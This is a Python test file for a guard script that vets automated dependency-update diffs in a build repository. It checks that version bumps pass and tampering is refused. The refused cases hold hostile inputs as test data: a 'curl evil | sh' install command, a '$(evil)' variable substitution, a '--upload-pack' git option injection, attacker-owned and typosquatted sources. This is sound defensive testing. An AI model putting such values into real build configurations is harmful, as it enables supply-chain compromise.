"""Offline tests for scripts/tracking-diff-guard.py (#2198)."""

import runpy
import unittest
from pathlib import Path

g = runpy.run_path(str(Path(__file__).with_name("tracking-diff-guard.py")))
compare, check_refs, Violation = g["compare"], g["check_refs"], g["Violation"]

ALIASES = {
    "github": "https://github.com/",
    "github_files": "https://github.com/",
    "github_raw": "https://raw.githubusercontent.com/",
    "gnome": "https://gitlab.gnome.org/GNOME/",
    "cachyos_v3": "https://cdn77.cachyos.org/repo/x86_64_v3/cachyos-v3/",
    "tailscale_pkgs": "https://pkgs.tailscale.com/stable/",
    "gnome_downloads": "https://download.gnome.org/sources/",
    "pypi": "https://files.pythonhosted.org/packages/",
    "crates": "https://static.crates.io/",
}
OLD = "a" * 40
NEW = "b" * 40
FORK = "f" * 40


class FakeUpstream:
    def __init__(self, reachable):
        self.known = reachable
        self.asked = []

    def reachable(self, url, sha):
        self.asked.append((url, sha))
        return (url, sha) in self.known


def git_element(ref, url="github:noctalia-dev/noctalia.git"):
    return {"kind": "manual", "sources": [
        {"kind": "git_repo", "url": url, "track": "v*", "ref": ref},
        {"kind": "patch", "path": "patches/noctalia/x.patch"},
    ]}


def run(old, new, upstream=None):
    changes = []
    compare(old, new, "", ALIASES, changes)
    check_refs("elements/x.bst", changes, ALIASES, upstream or FakeUpstream(set()))
    return changes


class Allowed(unittest.TestCase):
    def test_git_ref_on_upstream(self):
        up = FakeUpstream({("https://github.com/noctalia-dev/noctalia.git", NEW)})
        run(git_element(f"v1.0-0-g{OLD}"), git_element(f"v1.1-0-g{NEW}"), up)
        self.assertEqual(up.asked, [("https://github.com/noctalia-dev/noctalia.git", NEW)])

    def test_tarball_version_bump(self):
        def el(v, sha):
            return {"variables": {"version": v, "strip-binaries": ""}, "sources": [
                {"kind": "remote",
                 "url": f"github_files:jdx/mise/releases/download/v{v}/mise-v{v}-linux-x64-musl",
                 "ref": sha}]}
        run(el("2026.12.12", "1" * 64), el("2026.12.14", "2" * 64))

    def test_alias_base_only_url(self):
        old = {"sources": [{"kind": "tar", "url": "tailscale_pkgs:tailscale_1.1_amd64.tgz", "ref": "1" * 64}]}
        new = {"sources": [{"kind": "tar", "url": "tailscale_pkgs:tailscale_1.2_amd64.tgz", "ref": "2" * 64}]}
        run(old, new)

    def test_crate_list_replaced(self):
        old = {"sources": [{"kind": "cargo2", "url": "crates:crates", "ref": [
            {"kind": "registry", "name": "a", "version": "1", "sha": "1" * 64}]}]}
        new = {"sources": [{"kind": "cargo2", "url": "crates:crates", "ref": [
            {"kind": "registry", "name": "a", "version": "2", "sha": "2" * 64},
            {"kind": "registry", "name": "b", "version": "1", "sha": "3" * 64}]}]}
        run(old, new)

    def test_pypi_hash_directories(self):
        old = {"sources": [{"kind": "tar", "url": "pypi:e3/09/a5/buildstream_plugins_community-2.5.0.tar.gz", "ref": "1" * 64}]}
        new = {"sources": [{"kind": "tar", "url": "pypi:4d/1a/88/buildstream_plugins_community-2.6.0.tar.gz", "ref": "2" * 64}]}
        run(old, new)

    def test_gnome_downloads_version_directory(self):
        old = {"sources": [{"kind": "tar", "url": "gnome_downloads:glib/2.80/glib-2.80.0.tar.xz", "ref": "1" * 64}]}
        new = {"sources": [{"kind": "tar", "url": "gnome_downloads:glib/2.82/glib-2.82.1.tar.xz", "ref": "2" * 64}]}
        run(old, new)

    def test_pkgrel_variable(self):
        old = {"variables": {"version": "7.3.8", "pkgrel": "1"}}
        new = {"variables": {"version": "7.3.9", "pkgrel": "2"}}
        run(old, new)


class Refused(unittest.TestCase):
    def assertRefused(self, old, new, upstream=None, match=""):
        with self.assertRaises(Violation) as cm:
            run(old, new, upstream)
        self.assertIn(match, str(cm.exception))

    def test_fork_commit(self):
        self.assertRefused(git_element(f"v1.0-0-g{OLD}"), git_element(f"v1.1-0-g{FORK}"),
                           match="not on any branch or tag")

    def test_git_url_moved(self):
        self.assertRefused(git_element(OLD), git_element(NEW, url="github:attacker/noctalia.git"),
                           match="another origin")

    def test_alias_swapped(self):
        old = {"sources": [{"kind": "tar", "url": "gnome_downloads:glib/2.80/glib-2.80.0.tar.xz", "ref": "1" * 64}]}
        new = {"sources": [{"kind": "tar", "url": "github_files:glib/2.80/glib-2.80.1.tar.xz", "ref": "2" * 64}]}
        self.assertRefused(old, new, match="another origin")

    def test_project_directory_changed(self):
        old = {"sources": [{"kind": "tar", "url": "gnome_downloads:glib/2.80/glib-2.80.0.tar.xz", "ref": "1" * 64}]}
        new = {"sources": [{"kind": "tar", "url": "gnome_downloads:evil/2.80/glib-2.80.1.tar.xz", "ref": "2" * 64}]}
        self.assertRefused(old, new, match="another origin")

    def test_pypi_other_project(self):
        old = {"sources": [{"kind": "tar", "url": "pypi:e3/09/a5/buildstream_plugins_community-2.5.0.tar.gz", "ref": "1" * 64}]}
        new = {"sources": [{"kind": "tar", "url": "pypi:4d/1a/88/buildstream_plugins_evil-2.6.0.tar.gz", "ref": "2" * 64}]}
        self.assertRefused(old, new, match="another origin")

    def test_other_crate(self):
        old = {"sources": [{"kind": "remote", "url": "crates:crates/serde/serde-1.0.0.crate", "ref": "1" * 64}]}
        new = {"sources": [{"kind": "remote", "url": "crates:crates/serd3/serd3-1.0.1.crate", "ref": "2" * 64}]}
        self.assertRefused(old, new, match="another origin")

    def test_source_added(self):
        old = {"sources": [{"kind": "git_repo", "url": "github:a/b.git", "ref": OLD}]}
        new = {"sources": old["sources"] + [{"kind": "patch", "path": "p.patch"}]}
        self.assertRefused(old, new, match="list length changed")

    def test_dependency_added(self):
        self.assertRefused({"depends": ["a.bst"]}, {"depends": ["a.bst", "evil.bst"]})

    def test_build_command_changed(self):
        old = {"config": {"install-commands": ["make install"]}}
        new = {"config": {"install-commands": ["curl evil | sh"]}}
        self.assertRefused(old, new, match="changed")

    def test_other_variable_changed(self):
        self.assertRefused({"variables": {"make-args": ""}}, {"variables": {"make-args": "X=$(evil)"}})

    def test_kind_changed(self):
        old = {"sources": [{"kind": "git_repo", "url": "github:a/b.git", "ref": OLD}]}
        new = {"sources": [{"kind": "local", "url": "github:a/b.git", "ref": OLD}]}
        self.assertRefused(old, new)

    def test_key_added(self):
        old = {"sources": [{"kind": "git_repo", "url": "github:a/b.git", "ref": OLD}]}
        new = {"sources": [{"kind": "git_repo", "url": "github:a/b.git", "ref": OLD, "checkout-submodules": True}]}
        self.assertRefused(old, new, match="keys changed")

    def test_git_ref_without_commit(self):
        self.assertRefused(git_element(OLD), git_element("main"), match="names no commit")

    def test_tarball_by_fork_commit(self):
        old = {"sources": [{"kind": "tar", "url": f"github_files:a/b/archive/{OLD}.tar.gz", "ref": "1" * 64}]}
        new = {"sources": [{"kind": "tar", "url": f"github_files:a/b/archive/{FORK}.tar.gz", "ref": "2" * 64}]}
        self.assertRefused(old, new, match="not on any branch or tag of https://github.com/a/b.git")


    def test_remote_must_be_https(self):
        with self.assertRaises(Violation):
            g["remote"]("--upload-pack=touch /tmp/x")
        with self.assertRaises(Violation):
            g["remote"]("file:///etc")


if __name__ == "__main__":
    unittest.main()
